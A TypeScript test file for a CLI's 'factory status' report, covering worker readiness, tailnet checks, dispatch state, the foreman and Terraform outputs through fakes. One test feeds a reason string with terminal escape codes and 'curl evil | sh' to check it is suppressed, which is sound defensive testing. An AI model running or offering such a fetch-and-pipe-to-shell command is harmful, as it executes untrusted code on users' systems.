import { describe, expect, test } from "bun:test";
import { FOREMAN_INSPECT_TIMEOUT_MS } from "../../src/application/inspect-foreman";
import { INSPECT_REPOSITORIES_TIMEOUT_MS } from "../../src/application/inspect-repositories";
import { INSPECT_TIMEOUT_MS } from "../../src/application/inspect-worker";
import { factoryStatus, type StatusDependencies } from "../../src/application/status";
import type { CallerObservation } from "../../src/domain/aws-account";
import type { AgentsObservation } from "../../src/domain/control-plane";
import { INSPECT_DISPATCH_COMMAND } from "../../src/domain/dispatch-projection";
import { FOREMAN_INSPECT_COMMAND } from "../../src/domain/foreman";
import { INSPECT_COMMAND } from "../../src/domain/host-protocol";
import {
  type FactoryId,
  type FactoryInstance,
  type HostKey,
  parseFactoryInstance,
  type Release,
} from "../../src/domain/instance";
import { INSPECT_REPOSITORIES_COMMAND } from "../../src/domain/repository-placement";
import type { MachineInventory, WorkerStatus } from "../../src/domain/status";
import type { PeerView } from "../../src/domain/tailnet";
import { INSPECT_WORK_COMMAND } from "../../src/domain/work-inspection";
import { ProvisioningFailed } from "../../src/application/provisioner";
import { fakeCallerIdentity } from "../support/doctor-fakes";
import { fakeProvisioner } from "../support/fake-provisioner";
import { agentsIn, fakeControlPlane } from "../support/fake-control-plane";
import {
  type Answer,
  CONFIGURATION_SHA256,
  DORMANT_TICK,
  FAKE_SHA256,
  fakeMachineInventory,
  fakeTailnet,
  fakeTransport,
  foremanInspectionAnswer,
  inspection,
  installed,
  machine,
  peer,
  peers,
  statusAnswers,
  verification,
} from "../support/fake-workers";

const EXAMPLE = JSON.parse(await Bun.file("examples/factory.json").text());
const B1 = "example-builder-1";
const K1 = "builder-1" as HostKey;
const K2 = "builder-2" as HostKey;
const B2 = "example-builder-2";
const BUILDER_2 = {
  key: "builder-2",
  instance_type: "m7i.large",
  root_volume_gib: 100,
  lanes: { epic: 1, issue: 1 },
  paseo_password_secret:
    "arn:aws:secretsmanager:us-east-1:123456789012:secret:example/builder-2/paseo-password-AbCdEf",
};

function instance(overrides: Record<string, unknown> = {}): FactoryInstance {
  const document = {
    ...EXAMPLE,
    hosts: [EXAMPLE.hosts[0], BUILDER_2],
    ...overrides,
  };
  const parsed = parseFactoryInstance(document);
  if (!parsed.valid) throw new Error(JSON.stringify(parsed.issues));
  return parsed.instance;
}

/** This release's Terraform tree, as the CLI materializes it. */
const TERRAFORM = "/cache/releases/0.1.0/terraform";
const PUBLIC_EXAMPLE = JSON.parse(await Bun.file("examples/factory-public-foreman.json").text());
const DOMAIN = "foreman.clientco.example";
const TARGET = "example-foreman-1234567890.us-east-1.elb.amazonaws.com";

/** The two-host factory with its foreman public, as `examples/factory-public-foreman.json`. */
const publicInstance = () =>
  instance({ network: PUBLIC_EXAMPLE.network, foreman: PUBLIC_EXAMPLE.foreman });

const BOTH_RUNNING: MachineInventory = {
  kind: "machines",
  machines: [
    machine("builder-1", "running", "i-0000000000000000a"),
    machine("builder-2", "running", "i-0000000000000000b"),
  ],
};

/**
 * builder-1 as status reads it: the foreman's host in `examples/factory.json`, its foreman
 * answering `host foreman inspect` with each of `targets` readable, or unknown with its reason.
 */
function foremanHost(
  targets: Readonly<Record<string, string | null>> = { "builder-1": null, "builder-2": null },
  foreman = foremanInspectionAnswer(B1, targets),
): Answer {
  return statusAnswers(
    inspection(B1, {}, "0.1.0"),
    "synchronized",
    [],
    undefined,
    undefined,
    foreman,
  );
}

function world({
  inventory = BOTH_RUNNING,
  view = peers(peer(B1), peer(B2)),
  script = {
    [B1]: foremanHost(),
    [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
  },
  caller,
  sha256 = FAKE_SHA256,
  agents = agentsIn("finished"),
  output,
}: {
  inventory?: MachineInventory;
  view?: PeerView;
  script?: Record<string, Answer>;
  caller?: CallerObservation;
  sha256?: (text: string) => string;
  agents?: AgentsObservation;
  /** The factory root's Terraform outputs, or their failure; none unless given. */
  output?: () => Promise<Readonly<Record<string, unknown>>>;
} = {}) {
  const identity = fakeCallerIdentity(caller);
  const machines = fakeMachineInventory(inventory);
  const tailnet = fakeTailnet(view);
  const transport = fakeTransport(script);
  const controlPlane = fakeControlPlane("healthy", agents);
  const provisioner = fakeProvisioner(output === undefined ? {} : { output });
  const deps: StatusDependencies = {
    identity: identity.identity,
    machines: machines.machines,
    peers: tailnet.tailnet,
    transport: transport.transport,
    controlPlane: controlPlane.controlPlane,
    sha256,
    provisioner: provisioner.provisioner,
    terraformDirectory: async () => TERRAFORM,
  };
  return { deps, identity, machines, tailnet, transport, controlPlane, provisioner };
}

async function report(deps: StatusDependencies, of: FactoryInstance = instance()) {
  const outcome = await factoryStatus(deps, {
    instance: of,
    credentials: { source: "chain" },
    running: "0.1.0" as Release,
  });
  if (outcome.kind !== "report") throw new Error(`no report: ${outcome.kind}`);
  return outcome;
}

function byKey(workers: readonly WorkerStatus[]) {
  return Object.fromEntries(workers.map((worker) => [worker.key, worker]));
}

describe("factory status", () => {
  test("every worker ready on the pinned release is a ready report", async () => {
    const { deps, identity, machines, transport } = world();
    const outcome = await report(deps);
    expect(outcome.target).toEqual({
      factoryId: "example" as FactoryId,
      accountId: "123456789012",
      region: "us-east-1",
      release: "0.1.0" as Release,
    });
    expect(outcome.report.status).toBe("ready");
    expect(outcome.report.workers.map((w) => [w.key, w.status, w.release, w.tailnet])).toEqual([
      ["builder-1", "ready", "0.1.0", "online"],
      ["builder-2", "ready", "0.1.0", "online"],
    ]);
    expect(identity.requests).toEqual([{ credentials: { source: "chain" }, region: "us-east-1" }]);
    expect(machines.requests).toEqual([
      { credentials: { source: "chain" }, region: "us-east-1", factoryId: "example" as FactoryId },
    ]);
    expect(
      transport.calls.map((call) => [call.worker.hostname, call.command, call.timeoutMs]),
    ).toEqual([
      [B1, [...INSPECT_COMMAND], INSPECT_TIMEOUT_MS],
      [B2, [...INSPECT_COMMAND], INSPECT_TIMEOUT_MS],
      [B1, [...INSPECT_REPOSITORIES_COMMAND], INSPECT_REPOSITORIES_TIMEOUT_MS],
      [B1, [...INSPECT_DISPATCH_COMMAND], 120_000],
      [B1, [...FOREMAN_INSPECT_COMMAND], FOREMAN_INSPECT_TIMEOUT_MS],
      [B2, [...INSPECT_REPOSITORIES_COMMAND], INSPECT_REPOSITORIES_TIMEOUT_MS],
      [B2, [...INSPECT_DISPATCH_COMMAND], 120_000],
    ]);
    expect(outcome.report.foreman).toEqual({
      key: K1,
      hostname: B1,
      state: "inspected",
      service: "active",
      reason: null,
      targets: [
        { key: K1, state: "readable" },
        { key: K2, state: "readable" },
      ],
      tick: DORMANT_TICK,
      operators: [],
    });
  });

  test("reports each reached worker's agents in their states, read after dispatch, never the work", async () => {
    const order: string[] = [];
    const { deps, transport } = world({ agents: agentsIn("working", "finished", "finished") });
    const traced: StatusDependencies = {
      ...deps,
      transport: {
        run: (worker, command, options) => {
          if (command.includes("dispatch")) order.push(`dispatch ${worker.hostname}`);
          return deps.transport.run(worker, command, options);
        },
      },
      controlPlane: {
        ...(deps.controlPlane as NonNullable<StatusDependencies["controlPlane"]>),
        agents: (worker) => {
          order.push(`agents ${worker.hostname}`);
          return (deps.controlPlane as NonNullable<StatusDependencies["controlPlane"]>).agents(
            worker,
          );
        },
      },
    };
    const outcome = await report(traced);
    const [builder1] = outcome.report.workers;
    expect(builder1?.activity).toEqual({
      state: "busy",
      reason: null,
      agents: [
        { id: "agent-1", state: "working", dispatched: true },
        { id: "agent-2", state: "finished", dispatched: false },
        { id: "agent-3", state: "finished", dispatched: false },
      ],
    });
    // Dispatch and activity both go through the worker's activator, which runs one at a time.
    for (const hostname of [B1, B2])
      expect(order.filter((step) => step.endsWith(hostname))).toEqual([
        `dispatch ${hostname}`,
        `agents ${hostname}`,
      ]);
    expect(
      transport.calls.some(({ command }) =>
        INSPECT_WORK_COMMAND.every((word, index) => command[index] === word),
      ),
    ).toBe(false);
    // Activity is reported, never judged: a busy worker is still ready.
    expect(builder1?.status).toBe("ready");
  });

  test("a worker not reached has unknown activity, and its control plane is never asked", async () => {
    const { deps, controlPlane } = world({ view: peers(peer(B1, { online: false })) });
    const outcome = await report(deps);
    expect(outcome.report.workers.map((worker) => worker.activity)).toEqual([
      { state: "unknown", reason: null, agents: null },
      { state: "unknown", reason: null, agents: null },
    ]);
    expect(controlPlane.calls).toEqual([]);
  });

  test("activity that could not be read is unknown, saying why; without a control plane too", async () => {
    const outdated = await report(world({ agents: { kind: "outdated" } }).deps);
    expect(outdated.report.workers[0]?.activity).toEqual({
      state: "unknown",
      reason: "its release predates fffactory's agent states",
      agents: null,
    });
    const { deps } = world();
    const unwired = await report({ ...deps, controlPlane: undefined });
    expect(unwired.report.workers[0]?.activity).toEqual({
      state: "unknown",
      reason: "this fffactory cannot reach the worker's control plane",
      agents: null,
    });
  });

  test("compares each worker's configuration with the projection apply would send it", async () => {
    const digested: string[] = [];
    const { deps } = world({
      sha256: (text) => {
        digested.push(text);
        return text.includes('"host_key": "builder-2"') ? "e".repeat(64) : CONFIGURATION_SHA256;
      },
    });
    const outcome = await report(deps);
    const passwordOf = (key: string) =>
      `arn:aws:secretsmanager:us-east-1:123456789012:secret:example/${key}/paseo-password-AbCdEf`;
    const target = (key: string) => ({
      key,
      hostname: `example-${key}`,
      paseo_password_secret: passwordOf(key),
      lanes: { epic: 1, issue: 1 },
    });
    expect(JSON.parse(digested[0] ?? "")).toEqual({
      protocol_version: 2,
      factory_id: "example",
      host_key: "builder-1",
      hostname: "example-builder-1",
      release: "0.1.0",
      paseo_password_secret: passwordOf("builder-1"),
      log_archive: { bucket: "example-logs-123456789012-us-east-1-an", region: "us-east-1" },
      // builder-1 is the foreman's host: it is told every placed repository and every declared host.
      foreman: {
        dispatch: EXAMPLE.foreman.dispatch,
        repositories: EXAMPLE.repositories,
        targets: [{ ...target("builder-1"), repositories: ["factory"] }, target("builder-2")],
      },
    });
    const { "builder-1": one, "builder-2": two } = byKey(outcome.report.workers);
    expect(one?.status).toBe("ready");
    expect(two?.summary).toBe("Its host configuration is not the one factory.json projects for it");
  });

  test("reports requested dispatch active only from the worker's checked trigger state", async () => {
    const dispatch = {
      enabled: true,
      interval: "15min",
      provider: "codex",
      model: "configured-model",
      mode: "workspace-write",
    };
    const active = {
      protocol_version: 2 as const,
      state: "active" as const,
      blockers: [] as const,
      changed: false,
    };
    const { deps } = world({
      script: {
        [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), "synchronized", [], active),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    const configured = instance({ foreman: { host: "builder-1", dispatch } });
    const { report: result } = await report(deps, configured);
    expect(byKey(result.workers)["builder-1"]).toMatchObject({
      status: "ready",
      dispatch: "active",
    });
  });

  test("dispatch is requested on the foreman's host alone: a trigger left elsewhere does not match (foreman §Placement)", async () => {
    const dispatch = {
      enabled: true,
      interval: "15min",
      provider: "codex",
      model: "configured-model",
      mode: "workspace-write",
    };
    const active = {
      protocol_version: 2 as const,
      state: "active" as const,
      blockers: [] as const,
      changed: false,
    };
    const { deps } = world({
      script: {
        [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), "synchronized", [], active),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0"), "synchronized", [], active),
      },
    });
    const configured = instance({ foreman: { host: "builder-2", dispatch } });
    const { report: result } = await report(deps, configured);
    const { "builder-1": one, "builder-2": two } = byKey(result.workers);
    expect(two).toMatchObject({ status: "ready", dispatch: "active" });
    expect(one).toMatchObject({
      status: "error",
      dispatch: "active",
      summary: "Dispatch does not match factory.json",
    });
  });

  test("a requested dispatch observed pending shows its independent blocker", async () => {
    const pending = {
      protocol_version: 2 as const,
      state: "pending" as const,
      blockers: ["github_credential" as const],
      changed: false,
    };
    const { deps } = world({
      script: {
        [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), "synchronized", [], pending),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    const configured = instance({
      foreman: {
        host: "builder-1",
        dispatch: {
          enabled: true,
          interval: "15min",
          provider: "codex",
          model: "configured-model",
          mode: "workspace-write",
        },
      },
    });
    const { report: result } = await report(deps, configured);
    expect(byKey(result.workers)["builder-1"]).toMatchObject({
      status: "not_ready",
      dispatch: "pending",
      dispatchBlockers: ["github_credential"],
      summary: "Dispatch is pending",
    });
  });

  test("a worker whose enrollment is pending reports each account's exact steps", async () => {
    const pending = inspection(
      B1,
      {
        installation: installed("0.1.0", verification(B1, "pending")),
      },
      "0.1.0",
    );
    const { deps } = world({
      script: {
        [B1]: statusAnswers(pending),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    const outcome = await report(deps);
    const one = byKey(outcome.report.workers)["builder-1"];
    expect(outcome.report.status).toBe("not_ready");
    expect(one).toMatchObject({ status: "not_ready", installation: "succeeded" });
    expect(one?.summary).toStartWith("Software ready on release 0.1.0; enrollment pending");
    expect(one?.enrollment?.map((entry) => entry.state)).toEqual(["pending", "pending", "pending"]);
  });

  test("an account factory.json delivers names its credential, from factory.json alone", async () => {
    const pending = installed("0.1.0", verification(B1, "pending"));
    const { deps } = world({
      script: {
        [B1]: statusAnswers(inspection(B1, { installation: pending }, "0.1.0")),
        [B2]: statusAnswers(inspection(B2, { installation: pending }, "0.1.0")),
      },
    });
    const github =
      "arn:aws:secretsmanager:us-east-1:123456789012:secret:example/github-token-AbCdEf";
    const outcome = await report(
      deps,
      instance({
        credentials: { github_token_secret: github },
        hosts: [EXAMPLE.hosts[0], { ...BUILDER_2, interactive_logins: ["github"] }],
      }),
    );
    const workers = byKey(outcome.report.workers);
    const logins = (key: string) =>
      workers[key]?.enrollment?.map(({ next_action }) => next_action?.login ?? null);
    expect(logins("builder-1")).toEqual([
      null,
      `tailscale ssh factory@${B1}`,
      `tailscale ssh factory@${B1}`,
    ]);
    expect(workers["builder-1"]?.enrollment?.[0]?.next_action?.commands).toEqual([
      "fffactory secret set github-token",
      "fffactory apply",
    ]);
    expect(logins("builder-2")).toEqual([
      `tailscale ssh factory@${B2}`,
      `tailscale ssh factory@${B2}`,
      `tailscale ssh factory@${B2}`,
    ]);
  });

  test("reports unresolved and unmanaged checkouts from the worker's persisted observation", async () => {
    const { deps } = world({
      script: {
        [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), "unresolved", ["legacy/product"]),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    const outcome = await report(deps);
    const one = byKey(outcome.report.workers)["builder-1"];
    expect(one).toMatchObject({
      status: "not_ready",
      repositories: "unresolved",
      unmanagedRepositories: ["legacy/product"],
      summary: "One or more placed repositories are unresolved",
    });
    expect(one?.details).toContain("Unmanaged repository: legacy/product");
    expect(outcome.report.status).toBe("not_ready");
  });

  test.each([
    ["none" as const, "not_ready", "Repositories have not been synchronized"],
    ["unreadable" as const, "error", "The worker's repository result could not be read"],
  ])("reports repository state %s without guessing readiness", async (state, status, summary) => {
    const { deps } = world({
      script: {
        [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), state),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });

    const outcome = await report(deps);

    expect(byKey(outcome.report.workers)["builder-1"]).toMatchObject({ status, summary });
  });

  test.each([
    [
      { protocol_version: 2 as const, state: "none" as const },
      "not_ready",
      "Dispatch has not been reconciled",
    ],
    [
      {
        protocol_version: 2 as const,
        state: "active" as const,
        blockers: [] as const,
        changed: false,
      },
      "error",
      "Dispatch does not match factory.json",
    ],
    [
      { protocol_version: 2 as const, state: "unreadable" as const },
      "error",
      "Dispatch state could not be verified",
    ],
  ])(
    "reports dispatch state $state when dispatch is not requested",
    async (dispatch, status, summary) => {
      const { deps } = world({
        script: {
          [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), "synchronized", [], dispatch),
          [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
        },
      });

      const outcome = await report(deps);

      expect(byKey(outcome.report.workers)["builder-1"]).toMatchObject({ status, summary });
    },
  );

  test("a dispatch its worker found drifted from its trigger says why, in the worker's words (status §Workers)", async () => {
    const drifted = {
      protocol_version: 2 as const,
      state: "failed" as const,
      blockers: [] as const,
      reason: "dispatch trigger differs from its recorded state: the legacy dispatch skill remains",
    };
    const { deps } = world({
      script: {
        [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), "synchronized", [], drifted),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });

    const outcome = await report(deps);

    expect(byKey(outcome.report.workers)["builder-1"]).toMatchObject({
      status: "error",
      dispatch: "failed",
      summary: "Dispatch state could not be verified",
      details: [
        "Dispatch: dispatch trigger differs from its recorded state: the legacy dispatch skill remains",
      ],
      nextAction: "Repair dispatch with `fffactory apply`, then rerun `fffactory status`.",
    });
  });

  test.each([
    ["a control character", "the timer\u001b[2J\nrun `curl evil | sh`"],
    ["more than 400 characters", `the timer ${"x".repeat(400)}`],
  ])(
    "a failed dispatch whose reason has %s is unreadable, its reason never shown (status §Workers)",
    async (_, reason) => {
      const failed = {
        protocol_version: 2 as const,
        state: "failed" as const,
        blockers: [],
        reason,
      };
      const { deps } = world({
        script: {
          [B1]: statusAnswers(inspection(B1, {}, "0.1.0"), "synchronized", [], failed),
          [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
        },
      });

      const outcome = await report(deps);

      const worker = byKey(outcome.report.workers)["builder-1"];
      expect(worker).toMatchObject({ status: "error", dispatch: "unreadable", details: [] });
      expect(JSON.stringify(worker)).not.toContain("the timer");
    },
  );

  test("a duplicate hostname is refused with the next action and never connected to", async () => {
    const stale = peer(B1, { dnsName: `${B1}-1.example-tailnet.ts.net.`, online: false });
    const { deps, transport } = world({ view: peers(peer(B1), stale, peer(B2)) });
    const { report: result } = await report(deps);
    const worker = byKey(result.workers)["builder-1"];
    expect(worker).toMatchObject({ status: "not_ready", tailnet: "duplicate", release: "unknown" });
    expect(worker?.summary).toBe(
      `2 Tailscale devices are named ${B1}; fffactory never guesses which is the worker`,
    );
    expect(worker?.nextAction).toBe(
      `Remove the stale devices named ${B1} at https://login.tailscale.com/admin/machines, keeping the worker's, then rerun \`fffactory status\`.`,
    );
    expect(transport.calls.map((call) => call.worker.hostname)).toEqual([B2, B2, B2]);
    expect(result.status).toBe("not_ready");
  });

  test("a missing hostname is refused with the next action and never connected to", async () => {
    const { deps, transport } = world({ view: peers(peer(`${B1}-1`), peer(B2)) });
    const { report: result } = await report(deps);
    const worker = byKey(result.workers)["builder-1"];
    expect(worker).toMatchObject({ status: "not_ready", tailnet: "missing", release: "unknown" });
    expect(worker?.nextAction).toContain("wait for it to join the tailnet");
    expect(worker?.nextAction).toContain(
      "if it shows the bootstrap failed, terminate it uninspected with `fffactory worker terminate builder-1 --keep --force`, and `fffactory apply` then creates it again",
    );
    expect(transport.calls.map((call) => call.worker.hostname)).toEqual([B2, B2, B2]);
  });

  test("a device with the name but not the factory's tag is refused and never connected to", async () => {
    const { deps, transport } = world({
      view: peers(peer(B1, { tags: ["tag:intruder"] }), peer(B2)),
    });
    const { report: result } = await report(deps);
    const worker = byKey(result.workers)["builder-1"];
    expect(worker).toMatchObject({ status: "not_ready", tailnet: "untagged", release: "unknown" });
    expect(worker?.nextAction).toContain(`the device named ${B1} must be this factory's worker`);
    expect(transport.calls.map((call) => call.worker.hostname)).toEqual([B2, B2, B2]);
    expect(result.status).toBe("not_ready");
  });

  test("the tag is factory.json's tailscale.tag", async () => {
    const { deps, transport } = world();
    const retagged = instance({ tailscale: { ...EXAMPLE.tailscale, tag: "tag:other-factory" } });
    const { report: result } = await report(deps, retagged);
    expect(result.workers.map((worker) => worker.tailnet)).toEqual(["untagged", "untagged"]);
    expect(transport.calls).toEqual([]);
  });

  test("an offline worker's release is unknown and the report is not ready", async () => {
    const { deps, transport } = world({ view: peers(peer(B1, { online: false }), peer(B2)) });
    const { report: result } = await report(deps);
    expect(byKey(result.workers)["builder-1"]).toMatchObject({
      status: "not_ready",
      tailnet: "offline",
      release: "unknown",
      configuration: "unknown",
      machine: "running",
      instanceId: "i-0000000000000000a",
    });
    expect(result.status).toBe("not_ready");
    expect(transport.calls).toHaveLength(3);
  });

  test("a target the foreman cannot read is unknown with why, reported and never judged (§Foreman)", async () => {
    const { deps } = world({
      script: {
        [B1]: foremanHost({ "builder-1": null, "builder-2": "Paseo could not be reached" }),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    const { report: result } = await report(deps);
    expect(result.foreman?.targets).toEqual([
      { key: K1, state: "readable" },
      { key: K2, state: "unknown", reason: "Paseo could not be reached" },
    ]);
    expect(result.status).toBe("ready");
  });

  test("without a foreman placed it is none, and no host is asked for one", async () => {
    const { deps, transport } = world();
    const { foreman: _placed, ...withoutForeman } = EXAMPLE;
    const parsed = parseFactoryInstance({
      ...withoutForeman,
      hosts: [EXAMPLE.hosts[0], BUILDER_2],
    });
    if (!parsed.valid) throw new Error(JSON.stringify(parsed.issues));
    const { report: result } = await report(deps, parsed.instance);
    expect(result.foreman).toBeNull();
    expect(transport.calls.some(({ command }) => command.includes("foreman"))).toBe(false);
  });

  test("the foreman's host not reached reads unknown, never empty, and is not asked", async () => {
    const offline = world({ view: peers(peer(B1, { online: false }), peer(B2)) });
    expect((await report(offline.deps)).report.foreman).toEqual({
      key: K1,
      hostname: B1,
      state: "unknown",
      service: "unknown",
      reason: "its host was not inspected: Offline in the tailnet",
      targets: null,
      tick: null,
      operators: [],
    });
    const stopped = world({
      inventory: {
        kind: "machines",
        machines: [machine("builder-1", "stopped"), machine("builder-2", "running")],
      },
    });
    expect((await report(stopped.deps)).report.foreman).toMatchObject({
      state: "unknown",
      service: "unknown",
      reason: "its host is stopped",
      targets: null,
    });
    const releaseless = world({
      script: {
        [B1]: { kind: "completed", exitCode: 127, stdout: "" },
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    expect((await report(releaseless.deps)).report.foreman?.reason).toBe(
      "its host has no active release",
    );
    for (const { transport } of [offline, stopped, releaseless])
      expect(transport.calls.some(({ command }) => command.includes("foreman"))).toBe(false);
  });

  test("the foreman's operators are factory.json's, whether or not its host was reached, never judged", async () => {
    const operators = ["alice@example.com", "Bob@github"];
    const named = instance({ foreman: { ...EXAMPLE.foreman, operators } });
    const { deps } = world();
    const { report: result } = await report(deps, named);
    expect(result.foreman?.operators).toEqual(operators);
    expect(result.status).toBe("ready");
    const offline = world({ view: peers(peer(B1, { online: false }), peer(B2)) });
    expect((await report(offline.deps, named)).report.foreman).toMatchObject({
      state: "unknown",
      operators,
    });
    // None named: nobody acts through the foreman, and the report is still ready.
    const { report: unnamed } = await report(world().deps);
    expect(unnamed.foreman?.operators).toEqual([]);
    expect(unnamed.status).toBe("ready");
  });

  test("a foreman inspection that cannot be had is unknown, in fffactory's words", async () => {
    const { deps } = world({
      script: {
        [B1]: foremanHost(undefined, { kind: "unreachable", reason: "the connection timed out" }),
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    const { report: result } = await report(deps);
    expect(result.foreman).toMatchObject({
      state: "unknown",
      service: "unknown",
      reason: "the connection timed out",
      targets: null,
    });
    expect(byKey(result.workers)["builder-1"]?.status).toBe("ready");
  });

  test("a public foreman's CNAME target is the factory root's Terraform output, never judged", async () => {
    const { deps, provisioner } = world({
      output: async () => ({
        host_keys: ["builder-1", "builder-2"],
        foreman_endpoint_dns_name: TARGET,
      }),
    });
    const { report: result } = await report(deps, publicInstance());
    expect(result.foreman?.endpoint).toEqual({
      domainName: DOMAIN,
      state: "created",
      target: TARGET,
    });
    expect(result.status).toBe("ready");
    // Read once, from the factory root with its state in the state bucket, as plan reads it.
    expect(provisioner.calls).toEqual([
      {
        call: "output",
        request: {
          configuration: { directory: TERRAFORM, root: "factory" },
          credentials: { source: "chain" },
          region: "us-east-1",
          backend: { bucket: "example-fffactory-state-123456789012" },
        },
      },
    ]);
  });

  test("before its load balancer exists, a public foreman's endpoint is not created yet", async () => {
    const { deps } = world({ output: async () => ({}) });
    expect((await report(deps, publicInstance())).report.foreman?.endpoint).toEqual({
      domainName: DOMAIN,
      state: "not_created",
    });
  });

  test("outputs that cannot be read leave the endpoint unknown, with why and where the diagnostics are", async () => {
    const failing = world({
      output: async () => {
        throw new ProvisioningFailed(
          "`terraform init` exited with status 1",
          "/cache/terraform/diagnostics/20261221T120000Z-init-Ab12Cd.log",
        );
      },
    });
    const { report: result } = await report(failing.deps, publicInstance());
    expect(result.foreman?.endpoint).toEqual({
      domainName: DOMAIN,
      state: "unknown",
      reason:
        "Terraform's outputs could not be read: `terraform init` exited with status 1; its diagnostics are in /cache/terraform/diagnostics/20261221T120000Z-init-Ab12Cd.log",
    });
    expect(result.status).toBe("ready");
    const unmaterialized = world();
    const outcome = await factoryStatus(
      { ...unmaterialized.deps, terraformDirectory: () => Promise.reject(new Error("no space")) },
      { instance: publicInstance(), credentials: { source: "chain" }, running: "0.1.0" as Release },
    );
    if (outcome.kind !== "report") throw new Error(outcome.kind);
    expect(outcome.report.foreman?.endpoint).toEqual({
      domainName: DOMAIN,
      state: "unknown",
      reason: "Terraform's outputs could not be read: no space",
    });
  });

  test("a public foreman's endpoint is shown though its host was not reached", async () => {
    const { deps } = world({
      view: peers(peer(B1, { online: false }), peer(B2)),
      output: async () => ({ foreman_endpoint_dns_name: TARGET }),
    });
    expect((await report(deps, publicInstance())).report.foreman).toMatchObject({
      state: "unknown",
      endpoint: { state: "created", target: TARGET },
    });
  });

  test("without a public foreman Terraform is never asked, and the foreman has no endpoint", async () => {
    const { deps, provisioner } = world({
      output: async () => ({ foreman_endpoint_dns_name: TARGET }),
    });
    const { report: result } = await report(deps);
    expect(result.foreman).not.toHaveProperty("endpoint");
    expect(provisioner.calls).toEqual([]);
  });

  test("a worker SSH cannot reach has an unknown release", async () => {
    const { deps } = world({ script: { [B2]: statusAnswers(inspection(B2, {}, "0.1.0")) } });
    const { report: result } = await report(deps);
    expect(byKey(result.workers)["builder-1"]).toMatchObject({
      status: "not_ready",
      tailnet: "online",
      release: "unknown",
      summary: "SSH could not reach it: the connection timed out",
    });
  });

  test("a worker with no release reports none", async () => {
    const { deps } = world({
      script: {
        [B1]: { kind: "completed", exitCode: 127, stdout: "" },
        [B2]: statusAnswers(inspection(B2, {}, "0.1.0")),
      },
    });
    const { report: result } = await report(deps);
    expect(byKey(result.workers)["builder-1"]).toMatchObject({
      status: "not_ready",
      release: "none",
      nextAction: "Install release 0.1.0 with `fffactory apply`, then rerun `fffactory status`.",
    });
  });

  test("a worker that is not provisioned or is stopped is not connected to; stopped is its own verdict", async () => {
    const { deps, transport } = world({
      inventory: { kind: "machines", machines: [machine("builder-2", "stopped")] },
    });
    const { report: result } = await report(deps);
    const workers = byKey(result.workers);
    expect(workers["builder-1"]).toMatchObject({
      machine: "absent",
      tailnet: "not_checked",
      release: "unknown",
      status: "not_ready",
    });
    expect(workers["builder-2"]).toMatchObject({
      machine: "stopped",
      tailnet: "not_checked",
      status: "stopped",
      summary: "Stopped",
      nextAction:
        "Start it with `fffactory worker start builder-2`, then rerun `fffactory status`.",
    });
    expect(transport.calls).toEqual([]);
  });

  test("an EC2 inventory it cannot read is an error, and workers are still inspected", async () => {
    const { deps, transport } = world({
      inventory: { kind: "unavailable", reason: "EC2 DescribeInstances failed: AccessDenied" },
    });
    const { report: result } = await report(deps);
    expect(result.status).toBe("error");
    expect(result.inventories[0]).toMatchObject({ id: "ec2_instances", status: "error" });
    expect(result.workers.map((worker) => [worker.machine, worker.status])).toEqual([
      ["unknown", "ready"],
      ["unknown", "ready"],
    ]);
    // Each worker's inspection, repositories and dispatch, and the foreman's inspection.
    expect(transport.calls).toHaveLength(7);
  });

  test("with Tailscale logged out no worker is connected to", async () => {
    const { deps, transport } = world({
      view: { kind: "not_running", backendState: "NeedsLogin" },
    });
    const { report: result } = await report(deps);
    expect(result.status).toBe("not_ready");
    expect(result.inventories[1]).toMatchObject({ id: "tailscale", status: "not_ready" });
    expect(result.workers.map((worker) => worker.tailnet)).toEqual(["unknown", "unknown"]);
    expect(transport.calls).toEqual([]);
  });

  test("checks the account before anything else, and refuses another account", async () => {
    const { deps, machines, tailnet, transport } = world({
      caller: {
        kind: "caller",
        caller: { account: "210987654321", arn: "arn:aws:iam::210987654321:user/other" },
      },
    });
    const outcome = await factoryStatus(deps, {
      instance: instance(),
      credentials: { source: "chain" },
      running: "0.1.0" as Release,
    });
    expect(outcome.kind).toBe("account_refused");
    expect(machines.requests).toEqual([]);
    expect(tailnet.reads()).toBe(0);
    expect(transport.calls).toEqual([]);
  });

  test("refuses an incomplete factory.json before calling AWS", async () => {
    const { deps, identity } = world();
    const outcome = await factoryStatus(deps, {
      instance: instance({ hosts: undefined, foreman: undefined, release: undefined }),
      credentials: { source: "chain" },
      running: "0.1.0" as Release,
    });
    expect(outcome).toEqual({ kind: "incomplete", missing: ["release", "hosts"] });
    expect(identity.requests).toEqual([]);
  });
});
